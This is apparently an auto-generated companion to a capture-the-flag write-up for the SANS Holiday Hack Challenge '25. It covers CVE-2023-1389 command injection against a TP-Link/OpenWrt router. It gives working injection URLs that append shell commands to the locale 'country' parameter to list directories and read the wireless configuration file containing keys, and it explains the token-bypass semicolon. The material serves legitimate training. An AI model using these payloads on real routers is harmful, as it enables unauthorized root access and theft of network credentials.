# SANS Holiday Hack Challenge '25

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-02E6CCCF061F7702`
> Repository: JoeLipinski/CTF-Writeups
> Original path: markdown/SANS Holiday Hack Challenge '25/The Open Door.md
> Source: https://github.com/JoeLipinski/CTF-Writeups/blob/5252d88d73c4d69499573bae113eeee6ccca2699/markdown/SANS%20Holiday%20Hack%20Challenge%20'25/The%20Open%20Door.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

1. Introduction 2. Setup 3. Reconnaissance 4. Exploitation 5. Post-Exploitation/Flag 6. Lessons Learned 7. References

## Concept

1. Introduction 2. Setup 3. Reconnaissance 4. Exploitation 5. Post-Exploitation/Flag 6. Lessons Learned 7. References

## Objective

Reproduce the documented solution for SANS Holiday Hack Challenge '25 and recover the flag.

## Prerequisites

- Operating System: Kali Tools Used: #Browser, #curl

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Command Injection via CVE-2023-1389
- Enumerate the Filesystem
- Enumerate the Filesystem (command 2)
- Read the Wireless Configuration File

## Tools

curl, file

## Phases

### exploitation: Command Injection via CVE-2023-1389

The vulnerability allows injecting shell commands into the country parameter of the locale write operation: Note: The server output from the injected command is only visible after sending the request twice (refresh the page to see output).

```bash
/cgi-bin/luci/;stok=/locale?operation=write&country=US;
```

**Expected:** output from the injected command is only visible after sending the request twice (refresh the page to see output).

### enumeration: Enumerate the Filesystem

Configuration files are typically located in /etc. Navigate to it: Interesting Discoveries: wireless — wireless configuration file

```bash
/cgi-bin/luci/;stok=/locale?operation=write&country=US;ls%20/
```

### enumeration: Enumerate the Filesystem (command 2)

Configuration files are typically located in /etc. Navigate to it: Interesting Discoveries: wireless — wireless configuration file

```bash
/cgi-bin/luci/;stok=/locale?operation=write&country=US;ls%20/etc/config
```

### analysis: Read the Wireless Configuration File

The file contains a key field with the flag value.

```bash
/cgi-bin/luci/;stok=/locale?operation=write&country=US;cat%20/etc/config/wireless
```

## Lessons Learned

- CVE research on version numbers: When a target exposes its software version, immediately search for known CVEs. A version number on a login page is a free recon gift.
- CVE-2023-1389 specifics: This vulnerability requires no authentication and affects the /cgi-bin/luci/ endpoint. The semicolon before stok= bypasses the token requirement; the injected command runs as root on the router.
- Delayed output is a hint: The need to submit twice before seeing output is characteristic of blind or semi-blind command injection — the command runs on the first request; the result surfaces on the second.
- /etc/config/ on OpenWrt routers: TP-Link routers running OpenWrt store all configuration (including wireless keys) in flat files under /etc/config/. This is a well-known target directory for post-exploitation.

## Source

- Repository: `JoeLipinski/CTF-Writeups`
- Path: `markdown/SANS Holiday Hack Challenge '25/The Open Door.md`
- Commit: `5252d88d73c4d69499573bae113eeee6ccca2699`
- URL: https://github.com/JoeLipinski/CTF-Writeups/blob/5252d88d73c4d69499573bae113eeee6ccca2699/markdown/SANS%20Holiday%20Hack%20Challenge%20'25/The%20Open%20Door.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
